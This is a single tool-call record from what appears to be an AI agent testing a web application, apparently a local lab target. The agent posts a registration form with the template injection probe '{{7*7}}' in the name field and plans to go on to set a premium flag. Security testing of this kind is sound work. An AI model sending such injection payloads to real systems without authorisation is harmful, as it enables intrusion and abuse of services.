# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect 302 to step2 with new sessionid; then GET step2→POST step2→POST step3 is_premium=on with unique email","directly_call_identifier":"post_step1_fresh_ssti","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: csrftoken=cDdIk1GjidZxGKyrJ6E7WTyjuh1tEB8w","https":"auto","method":"POST","post-params":"csrfmiddlewaretoken=hJHtKbXYi1k6CTVD6coXWE1dg07u57aWjcK1U2t7q49t8tjUF8SUInpmA7YNzy8i\u0026name={{7*7}}\u0026password=ArtGallery2026!xQ","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32842/accounts/register/step1/"}}
```

